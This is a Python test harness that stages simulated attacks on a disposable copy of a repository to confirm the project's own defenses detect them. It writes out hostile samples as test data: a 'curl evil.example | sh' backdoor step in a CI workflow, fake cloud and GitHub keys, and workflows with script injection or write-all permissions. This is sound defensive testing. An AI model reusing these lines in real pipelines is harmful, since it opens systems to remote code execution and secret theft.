#!/usr/bin/env python3
"""The sword: simulated attacks against OUR OWN defenses, run on a throw-away copy of this repo.
Each scenario tampers with the copy and asserts that a defense notices. Nothing touches live systems or third parties.
  python sentinel/sword.py        prints a table, appends evidence to sentinel/sword_history.jsonl, exit 1 if any defense missed
"""
import datetime, json, os, shutil, subprocess, sys, tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PY = sys.executable
FAKE_GH = 'ghp_' + 'Zq9X' * 9
FAKE_AWS = 'AKIA' + 'ABCDEFGHIJKLMNOP'
FAKE_GKEY = 'AIza' + 'Sy' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5pQr'


def run(cwd, *cmd, env=None):
    return subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, env=dict(os.environ, **(env or {})))


def w(d, rel, text, mode='w'):
    p = os.path.join(d, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, mode) as f:
        f.write(text)


def sentinel(d, env=None):
    r = run(d, PY, 'sentinel/check.py', env=env)
    return r.returncode, r.stdout


def audit(d):
    r = run(d, PY, 'sentinel/audit.py')
    return r.returncode, r.stdout


SC = []


def scenario(name, defense):
    def deco(fn):
        SC.append((name, defense, fn))
        return fn
    return deco


@scenario('control: untouched copy raises nothing', 'sentinel')
def _(d):
    rc, out = sentinel(d)
    return rc == 0 and 'CRIT' not in out, out.strip()[-80:]


@scenario('control: untouched copy passes the audit (no false alarm)', 'audit')
def _(d):
    rc, out = audit(d)
    return rc == 0, out.strip().splitlines()[-1]


@scenario('canary decoy edited', 'sentinel')
def _(d):
    w(d, 'canary/.env.production', 'STOLEN=1\n', 'a')
    rc, out = sentinel(d)
    return rc == 1 and 'CRIT' in out, 'exit %d' % rc


@scenario('canary decoy deleted', 'sentinel')
def _(d):
    os.remove(os.path.join(d, 'canary/passwords_backup.txt'))
    rc, out = sentinel(d)
    return rc == 1 and 'deleted' in out, 'exit %d' % rc


@scenario('new file dropped into canary/', 'sentinel')
def _(d):
    w(d, 'canary/dump.sql', 'x')
    rc, out = sentinel(d)
    return rc == 1 and 'is new' in out, 'exit %d' % rc


@scenario('workflow file modified (backdoor step)', 'sentinel')
def _(d):
    w(d, '.github/workflows/ci.yml', '      - run: curl evil.example | sh\n', 'a')
    rc, out = sentinel(d)
    return 'WARN' in out and 'ci.yml modified' in out, out.strip().splitlines()[0]


@scenario('new workflow added', 'sentinel')
def _(d):
    w(d, '.github/workflows/evil.yml', 'name: x\non: push\njobs: {}\n')
    rc, out = sentinel(d)
    return 'evil.yml is new' in out, out.strip().splitlines()[0]


@scenario('workflow deleted', 'sentinel')
def _(d):
    os.remove(os.path.join(d, '.github/workflows/sentinel.yml'))
    rc, out = sentinel(d)
    return 'sentinel.yml deleted' in out, out.strip().splitlines()[0]


@scenario('push by an unknown account', 'sentinel')
def _(d):
    rc, out = sentinel(d, {'GITHUB_EVENT_NAME': 'push', 'GITHUB_ACTOR': 'intruder', 'GITHUB_SHA': 'deadbeef00'})
    return rc == 1 and 'unknown account' in out, 'exit %d' % rc


@scenario('same alert not repeated on next run (no alert spam)', 'sentinel')
def _(d):
    w(d, 'canary/.env.production', 'x', 'a')
    sentinel(d)
    rc, out = sentinel(d)
    return '0 new alerts' in out, out.strip().splitlines()[-1]


for label, secret in (('GitHub token', 'token = ' + FAKE_GH), ('AWS access key', FAKE_AWS), ('Google API key', 'k=' + FAKE_GKEY),
                      ('private key block', '-----BEGIN ' + 'RSA PRIVATE KEY-----\nabc\n')):
    def mk(secret=secret):
        def f(d):
            w(d, 'notes/leak.txt', secret + '\n')
            rc, out = audit(d)
            leaked = any(x in out for x in (FAKE_GH, FAKE_AWS, FAKE_GKEY))
            return rc == 1 and 'HIGH' in out and not leaked, 'exit %d, value not printed' % rc
        return f
    scenario(f'planted fake {label}', 'audit')(mk())

for label, body, kind in (
    ('pull_request_target workflow', 'on: pull_request_target\npermissions: {contents: read}\njobs: {}\n', 'pull_request_target'),
    ('write-all permissions', 'on: push\npermissions: write-all\njobs: {}\n', 'write-all'),
    ('script injection via issue title', 'on: issues\npermissions: {contents: read}\njobs:\n  j:\n    steps:\n      - run: echo ${{ github.event.issue.title }}\n', 'script-injection'),
    ('secret echoed in a step', 'on: push\npermissions: {contents: read}\njobs:\n  j:\n    steps:\n      - run: echo ${{ secrets.TOKEN }}\n', 'echo-secret'),
):
    def mk2(body=body, kind=kind):
        def f(d):
            w(d, '.github/workflows/attack.yml', body)
            rc, out = audit(d)
            return rc == 1 and kind in out, 'exit %d' % rc
        return f
    scenario(f'malicious workflow: {label}', 'audit')(mk2())


def queue_case(shots):
    def f(d):
        w(d, 'film/QUEUE.json', json.dumps({'shots': shots}))
        r = run(d, PY, 'tools/queuecheck.py')
        return r.returncode == 1, r.stdout.strip().splitlines()[0]
    return f


scenario('malformed queue: unknown status', 'queuecheck')(queue_case([{'id': 'a', 'status': 'hacked'}]))
scenario('malformed queue: duplicate ids', 'queuecheck')(queue_case([{'id': 'a', 'status': 'done'}, {'id': 'a', 'status': 'done'}]))
scenario('malformed queue: done but clip missing', 'queuecheck')(queue_case([{'id': 'a', 'status': 'done', 'clip': 'film/clips/ghost.mp4'}]))
scenario('malformed queue: entry without id', 'queuecheck')(queue_case([{'status': 'done'}]))


@scenario('app code switched to plain http', 'assessor')
def _(d):
    w(d, 'app/lib/evil.dart', "const u = 'http://evil.example/x';\n")
    run(d, PY, 'assessor/assess.py', '--no-osv', '--out', os.path.join(d, 'r.md'))
    rep = open(os.path.join(d, 'r.md')).read()
    return '| APP-01 |' in rep and '**FAIL**' in [l for l in rep.splitlines() if l.startswith('| APP-01 |')][0], 'APP-01 flagged'


@scenario('PIN storage downgraded to plaintext', 'assessor')
def _(d):
    p = os.path.join(d, 'app/lib/security.dart')
    s = open(p).read().replace('sha256', 'plain').replace('pin_salt', 'nosalt')
    open(p, 'w').write(s)
    run(d, PY, 'assessor/assess.py', '--no-osv', '--out', os.path.join(d, 'r.md'))
    line = [l for l in open(os.path.join(d, 'r.md')).read().splitlines() if l.startswith('| APP-02 |')][0]
    return '**FAIL**' in line, 'APP-02 flagged'


@scenario('assessor refuses an out-of-scope target', 'assessor')
def _(d):
    sys.path.insert(0, os.path.join(d, 'assessor'))
    import importlib
    a = importlib.import_module('assess')
    try:
        a.web_checks('https://example.org/', {'web': ['https://z8180.github.io/sekhem-forge/']})
    except SystemExit as e:
        return 'REFUSED' in str(e), 'refused'
    return False, 'ran against out-of-scope host'


def ffmpeg_clip(d, name, vf):
    out = os.path.join(d, 'film/clips', name)
    os.makedirs(os.path.dirname(out), exist_ok=True)
    r = run(d, 'ffmpeg', '-y', '-v', 'error', '-f', 'lavfi', '-i', vf, '-t', '5', '-pix_fmt', 'yuv420p', out)
    return out, r.returncode == 0


@scenario('black clip submitted to the quality gate', 'clipcheck')
def _(d):
    if not shutil.which('ffmpeg'):
        return None, 'ffmpeg not available'
    out, ok = ffmpeg_clip(d, 'black.mp4', 'color=c=black:s=832x480:r=24')
    r = run(d, PY, 'tools/clipcheck.py', out)
    return ok and r.returncode == 1 and 'too dark' in r.stdout, r.stdout.strip()[:90]


@scenario('frozen clip submitted to the quality gate', 'clipcheck')
def _(d):
    if not shutil.which('ffmpeg'):
        return None, 'ffmpeg not available'
    out, ok = ffmpeg_clip(d, 'frozen.mp4', 'color=c=gray:s=832x480:r=24')
    r = run(d, PY, 'tools/clipcheck.py', out)
    return ok and r.returncode == 1, r.stdout.strip()[:90]


def main():
    rows, bad = [], 0
    for name, defense, fn in SC:
        d = tempfile.mkdtemp(prefix='sword-')
        try:
            shutil.copytree(ROOT, os.path.join(d, 'r'), ignore=shutil.ignore_patterns('node_modules', 'film', 'samples', 'assets', 'blender', 'kaggle', '__pycache__'), symlinks=True)
            wd = os.path.join(d, 'r')
            os.makedirs(os.path.join(wd, 'film/clips'), exist_ok=True)
            shutil.copy(os.path.join(ROOT, 'film/QUEUE.json'), os.path.join(wd, 'film/QUEUE.json'))
            ok, note = fn(wd)
        except Exception as e:
            ok, note = False, f'harness error {e}'
        finally:
            shutil.rmtree(d, ignore_errors=True)
        status = 'SKIP' if ok is None else ('CAUGHT' if ok else 'MISSED')
        bad += status == 'MISSED'
        rows.append({'scenario': name, 'defense': defense, 'result': status, 'note': note})
        print(f'{status:7} [{defense:10}] {name}  ({note})')
    c = {k: sum(1 for r in rows if r['result'] == k) for k in ('CAUGHT', 'MISSED', 'SKIP')}
    print('SUMMARY', c)
    with open(os.path.join(ROOT, 'sentinel', 'sword_history.jsonl'), 'a') as f:
        f.write(json.dumps({'ts': datetime.datetime.now(datetime.timezone.utc).isoformat(timespec='seconds'), 'summary': c, 'rows': rows}) + '\n')
    return 1 if bad else 0


if __name__ == '__main__':
    sys.exit(main())
